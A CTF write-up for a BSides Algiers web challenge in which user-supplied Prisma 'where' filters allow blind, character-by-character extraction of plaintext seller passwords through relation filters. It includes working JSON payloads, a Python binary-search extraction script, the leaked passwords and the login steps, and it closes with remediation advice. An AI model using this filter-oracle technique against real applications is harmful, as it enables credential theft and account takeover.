---
title: "Guessing via Prisma filters | BSides Algiers 2k26 The Two Halves writeup"
summary: "An API challenge that passes search conditions straight to Prisma. A record of filtering on a related table's password, binary-searching one character at a time based on whether items come back, and logging in."
comment: "Pass search conditions straight to Prisma and you can filter all the way down to passwords in a linked table. Using an ORM doesn't automatically make you safe."
---

A writeup of "Elden Lord: The Two Halves", a web challenge from BSides Algiers 2k26 CTF. The user's search conditions go straight to the ORM, so we can read a seller's password one character at a time, using only whether items come back.

> The Golden Order sundered Marika and Radagon, and swore their secret could never be read.
> A patient merchant's ledger will whisper it back to thee, one letter at a time.

- Connection: `https://web-elden-lord.challenges.bsides.shellmates.club` (shared across the Elden Lord series and by all teams)
- Files: `dist.zip` (full source of the "Roundtable Marketplace", Express + Prisma + SQLite)
- Tags: none
- Flag: `shellmates{w3lc0m3_t0_th3_r34lm_0f_sh4d0w}` (the only flag that came out of this path. See "Where I got stuck" below)

## First look

There are two tables: items (Item) and sellers (User) (`prisma/schema.prisma`).

```prisma
model User {
  email      String   @unique
  password   String
  loginScope String?
  otherHalfId Int?  @unique
  otherHalf   User? @relation("OtherHalf", fields: [otherHalfId], references: [id])
  itemsSold Item[] @relation("ItemsSold")
}

model Item {
  sellerId Int
  seller   User @relation("ItemsSold", fields: [sellerId], references: [id])
}
```

Passwords are plaintext, random on each startup (`src/db.js`).

```js
{ email: 'varre@shellmates.ctf',   ..., password: hex(8),  loginScope: 'varre' },   // 16 hex characters
{ email: 'radagon@shellmates.ctf', ..., password: hex(16), type: 'MONSTER_BOSS' },
{ email: 'marika@shellmates.ctf',  ..., password: hex(16), loginScope: 'marika' },  // 32 hex characters
...
await prisma.user.update({ where: { email: 'radagon@shellmates.ctf' }, data: { otherHalfId: id['Queen Marika'] } });
```

- Varré sells item `ER-005` (Blood Rose Bouquet).
- Marika sells nothing. But Marika is the `otherHalf` of Radagon, the seller of item `ER-006`.

The search endpoint (`src/app.js`):

```js
app.post('/api/filter', async (req, res) => {
  const filter = req.body && req.body.filter;
  const where = (filter && typeof filter === 'object' && typeof filter.where === 'object' && filter.where) || {};
  res.json(await prisma.item.findMany({ where }));
```

It passes the user's `where` **as is** to Prisma (a library for working with the DB).

## The bug

Prisma's `where` can filter on columns of related tables too (relation filters). So we can write a search like "items whose seller's password starts with X".

```json
{"filter":{"where":{"seller":{"email":"varre@shellmates.ctf","password":{"startsWith":"8"}}}}}
```

- If the condition matches, `ER-005` comes back. If not, an empty array comes back.
- Only items come back, never the password itself. But "returned / not returned" lets us check one character at a time. That is the "one letter at a time" in the description.

Marika has no items, but we can reach Marika through Radagon.

```json
{"filter":{"where":{"seller":{"otherHalf":{"email":"marika@shellmates.ctf","password":{...}}}}}}
```

If it matches, `ER-006` comes back. "The Two Halves" in the title refers to this link between Radagon and Marika.

## Solution

The live search requires login. I made a throwaway account with `/register` and used its cookie.

1. Confirm that relation filters work on the live server.

   - `{"seller":{"email":"varre@shellmates.ctf"}}` → only `ER-005` comes back
   - `{"seller":{"otherHalf":{"email":"marika@shellmates.ctf"}}}` → only `ER-006` comes back

2. Find the password one character at a time. I used the string comparison `gte` (greater than or equal) instead of `startsWith`.

   - SQLite's `LIKE` (what `startsWith` uses) is case-insensitive for letters. The live passwords might not be hex, so I used a case-sensitive comparison.
   - For each position, binary-search the largest c where "password >= known prefix + c" holds. Over the 95 printable characters, that is about 7 queries per character.
   - After each character, check with `equals` (exact match), and stop when it matches.

3. Results:

   - Varré: `8eac0bce05c74b3e`
   - Marika: `6a54a19b6643e17fa9e7677bd2e3f593`

4. Log in as each with `POST /login` (`email` and `password` as JSON). The responses are `{"success":true,"scoped":"varre"}` and `{"success":true,"scoped":"marika"}`.

5. Look at `/profile`. In the provided files the flag appears here directly, but the live server was different.

   - **Varré's room**: instructions for a ritual: "Name the one Mohg truly serves."

     ```
     POST /api/dynasty/audience
     Content-Type: application/json
     { "answer": "???" }
     ```

   - **Marika's room**: links to download the source and `RUNBOOK.md` for the later challenges (Protectors, Second Dimension). No flag.

6. Send `{"answer":"Miquella"}` with Varré's cookie. Mohg dedicated the dynasty to Miquella (from the original game's lore. Varré's item's `faction` is also Mohgwyn Dynasty). The response contained `flag` and a `portalKey` used in a later challenge.

## Script highlights and results

The script is `leak.py`. Results were saved to `out.txt`, progress to `err.txt`, and the two room pages to `prof_varre.html` and `prof_marika.html`.

The oracle ("yes" if at least one item comes back):

```python
def q(where):
    r = subprocess.run(['curl', '-s', '-m', '20', '-b', JAR, '-X', 'POST',
                        '-H', 'Content-Type: application/json',
                        '-d', json.dumps({'filter': {'where': where}}), B + '/api/filter'],
                       capture_output=True)
    time.sleep(0.12)
    return len(json.loads(r.stdout)) > 0
```

Binary search one character at a time:

```python
def leak(wrap, field='password'):
    cs = [chr(c) for c in range(32, 127)]
    pre = ''
    while True:
        if q(wrap({field: {'equals': pre}})): return pre
        lo, hi = 0, len(cs) - 1            # largest c with value >= pre+c
        while lo < hi:
            mid = (lo + hi + 1) // 2
            if q(wrap({field: {'gte': pre + cs[mid]}})): lo = mid
            else: hi = mid - 1
        pre += cs[lo]

v = lambda c: {'seller': dict(email='varre@shellmates.ctf', **c)}
m = lambda c: {'seller': {'otherHalf': dict(email='marika@shellmates.ctf', **c)}}
```

Results (`out.txt`):

```
varre 8eac0bce05c74b3e
marika 6a54a19b6643e17fa9e7677bd2e3f593
```

Progress (start of `err.txt`. Each line grows by one character):

```
8
8e
8ea
8eac
8eac0
```

I did not save the response from `/api/dynasty/audience`.

## Where I got stuck / takeaways

- **The live server differs from the provided files.** The provided files show two flags (`VARRE_FLAG`, `MARIKA_FLAG`) on `/profile`, but live there was one more puzzle past Varré (the ritual answer), and Marika's room was a place to get source code. Marika's page has a leftover comment, `portal key moved to Varré`. Don't stop at reading the provided files; look at the live responses.
- **Which challenge the flag belongs to.** The only flag from this path was `shellmates{w3lc0m3_t0_th3_r34lm_0f_sh4d0w}`. The response hands it over as "Mohg's rune", so check on the scoreboard which challenge to submit it to.
- At first I ran the script in a way that hid its progress, so I couldn't tell whether it was stuck or running. If you filter output through a pipe, it comes out all at once later. For long runs, write progress to a file as you go (`python3 -u`).
- On the shared server, each query took about 1 second. 48 characters took 7–8 minutes. Assuming hex would cut it to 4 queries per character, but if you assume the character set and are wrong, you have to start over. Look at 1–2 characters over a wide range first, then narrow it down.
- Never pass user-supplied search conditions straight to the ORM (a DB library). Even without concatenating SQL strings, if you let the attacker decide **the shape of the condition**, they can filter on secret columns in related tables. Define allowed columns with an allowlist, and drop conditions that follow relations.
- The passwords were stored in plaintext, so the leaked values worked directly for login.
